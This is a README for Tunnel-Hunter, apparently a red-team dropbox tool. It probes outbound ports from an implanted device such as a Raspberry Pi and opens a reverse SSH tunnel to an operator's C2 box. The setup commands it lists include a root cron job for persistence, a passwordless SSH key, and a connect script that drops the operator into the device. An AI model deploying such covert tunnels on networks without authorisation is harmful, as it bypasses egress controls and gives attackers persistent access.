image::https://github.com/H011YxW00D/Tunnel-Hunter/Tunnel-Hunter.png[Tunnel-Hunter]

The following steps should get you up and running. 

1. cd /opt/ 

2. On your Pi or Source device: git clone https://github.com/H011YxW00D/Tunnel-Hunter.git

3. cd Tunnel-Hunter and chmod +x *.sh

4. Edit the Tunnel-Hunter.sh script and change the line host="HOST OR IP" to say host="x.x.x.x" or host="host.domain.com" and save the file.

5. Setup a cron job if deploying for a RED Team: sudo crontab -e and enter: */1 * * * * ~/opt/Tunnel-Hunter/Tunnel-Hunter.sh > tunnel.log 2>&1

6. On your device that you will be connecting to (source) or Pi generate a new ssh key pair like so: ssh-keygen -t rsa (Do not use a password.) then scp id_rsa.pub <user>@<yourhost>:.ssh/authorized_keys to your C2 or haxor box. **(Note that if you have other keys on your C2 box it's safest to just manually copy the contents of id_ras.pub to your authorized_keys file manually.) **

7. Edit/Add your ports in your /etc/ssh/sshd_config accordingly. ;)

**Give it a test run. ./Tunnel-Hunter.sh. Since port 22 is the first port it tries, it will look like this:
(Note that if you run these manually the output will resemble what you see below. Just hit CTRL+C to quit. This is not the case if you are running via cron. If running via cron do a less /root/tunnel.log or tail -f /root/tunnel.log for troubleshooting)**

Example Output:
root@kaliPI:/opt# ./Tunnel-Hunter.sh 

  ______                       __      __  __            __
 /_  __/_  ______  ____  ___  / /     / / / /_  ______  / /____  _____
  / / / / / / __ \/ __ \/ _ \/ /_____/ /_/ / / / / __ \/ __/ _ \/ ___/
 / / / /_/ / / / / / / /  __/ /_____/ __  / /_/ / / / / /_/  __/ /
/_/  \__,_/_/ /_/_/ /_/\___/_/     /_/ /_/\__,_/_/ /_/\__/\___/_/

Description: Searches egress of common ports and establishes a SSH tunnel.
Written by Shane Rudy aka @H011YxW00D aka BlueSp4ce
ara1212@gmail.com

+-+-+-+-+-+-+-+ +-+-+-+ +-+ +-+-+-+-+-+-+-+-+-+
|H|u|n|t|i|n|g| |F|o|r| |A| |T|u|n|n|e|l|.|.|.|
+-+-+-+-+-+-+-+ +-+-+-+ +-+ +-+-+-+-+-+-+-+-+-+

**(If port 22 is open and since it is first in the list to try you will see only this indicating the tunnel is up)**

**Here is example output for a non allowed port 22 and allowed port of 8080:**

root@kaliPI:/opt# ./Tunnel-Hunter.sh 

  ______                       __      __  __            __
 /_  __/_  ______  ____  ___  / /     / / / /_  ______  / /____  _____
  / / / / / / __ \/ __ \/ _ \/ /_____/ /_/ / / / / __ \/ __/ _ \/ ___/
 / / / /_/ / / / / / / /  __/ /_____/ __  / /_/ / / / / /_/  __/ /
/_/  \__,_/_/ /_/_/ /_/\___/_/     /_/ /_/\__,_/_/ /_/\__/\___/_/

Description: Searches egress of common ports and establishes a SSH tunnel.
Written by Shane Rudy aka @H011YxW00D aka BlueSp4ce
ara1212@gmail.com

+-+-+-+-+-+-+-+ +-+-+-+ +-+ +-+-+-+-+-+-+-+-+-+
|H|u|n|t|i|n|g| |F|o|r| |A| |T|u|n|n|e|l|.|.|.|
+-+-+-+-+-+-+-+ +-+-+-+ +-+ +-+-+-+-+-+-+-+-+-+

ssh: connect to host 101.218.172.62 port 21: Connection timed out

ssh: connect to host 101.218.172.62 port 25: Connection timed out

ssh: connect to host 101.218.172.62 port 53: Connection timed out

**One again no output because a tunnel has been established.**
 

**Last Copy the Tunnel-Connect.sh script to your C2 or haxor box and chmod +x it if needed. Then to find the tunnel run:
 
./Tunnel-Connect.sh 

and you will see the following out put if port 22 is allowed: (It's tried first)**

  ______                       __      ______                            __
 /_  __/_  ______  ____  ___  / /     / ____/___  ____  ____  ___  _____/ /_
  / / / / / / __ \/ __ \/ _ \/ /_____/ /   / __ \/ __ \/ __ \/ _ \/ ___/ __/
 / / / /_/ / / / / / / /  __/ /_____/ /___/ /_/ / / / / / / /  __/ /__/ /_  
/_/  \__,_/_/ /_/_/ /_/\___/_/      \____/\____/_/ /_/_/ /_/\___/\___/\__/ 


Description: Searches for SSH Tunnels established by Tunnel-Hunter.
Written by Shane Rudy aka @H011YxW00D aka BlueSp4ce
ara1212@gmail.com

+-+-+-+-+-+-+-+ +-+-+-+ +-+ +-+-+-+-+-+-+
|F|i|n|d|i|n|g| |A| |T|u|n|n|e|l|.|.|.|
+-+-+-+-+-+-+-+ +-+-+-+ +-+ +-+-+-+-+-+-+

root@localhost's password: 

**If port 22 is not available but for example port 8080 is allowed you will see output like this:** 
root@cflabsstager:~# ./Tunnel-Connect.sh 

  ______                       __      ______                            __
 /_  __/_  ______  ____  ___  / /     / ____/___  ____  ____  ___  _____/ /_
  / / / / / / __ \/ __ \/ _ \/ /_____/ /   / __ \/ __ \/ __ \/ _ \/ ___/ __/
 / / / /_/ / / / / / / /  __/ /_____/ /___/ /_/ / / / / / / /  __/ /__/ /_  
/_/  \__,_/_/ /_/_/ /_/\___/_/      \____/\____/_/ /_/_/ /_/\___/\___/\__/ 

Description: Searches for SSH Tunnels established by Tunnel-Hunter.
Written by Shane Rudy aka @H011YxW00D aka BlueSp4ce
ara1212@gmail.com

+-+-+-+-+-+-+-+ +-+-+-+ +-+ +-+-+-+-+-+-+
|F|i|n|d|i|n|g| |A| |T|u|n|n|e|l|.|.|.|
+-+-+-+-+-+-+-+ +-+-+-+ +-+ +-+-+-+-+-+-+

ssh: connect to host localhost port 522: Connection refused

ssh: connect to host localhost port 521: Connection refused

ssh: connect to host localhost port 525: Connection refused

ssh: connect to host localhost port 553: Connection refused

ssh: connect to host localhost port 580: Connection refused

ssh: connect to host localhost port 5110: Connection refused

ssh: connect to host localhost port 5143: Connection refused

ssh: connect to host localhost port 5443: Connection refused

ssh: connect to host localhost port 5465: Connection refused

ssh: connect to host localhost port 5587: Connection refused

ssh: connect to host localhost port 5993: Connection refused

ssh: connect to host localhost port 5995: Connection refused

ssh: connect to host localhost port 53128: Connection refused

ssh: connect to host localhost port 53389: Connection refused

ssh: connect to host localhost port 55060: Connection refused

ssh: connect to host localhost port 55500: Connection refused

ssh: connect to host localhost port 58443: Connection refused

ssh: connect to host localhost port 51494: Connection refused **(next port is 8080)**

root@localhost's password: 

**Enter your password and you will be dropped into the source device.**



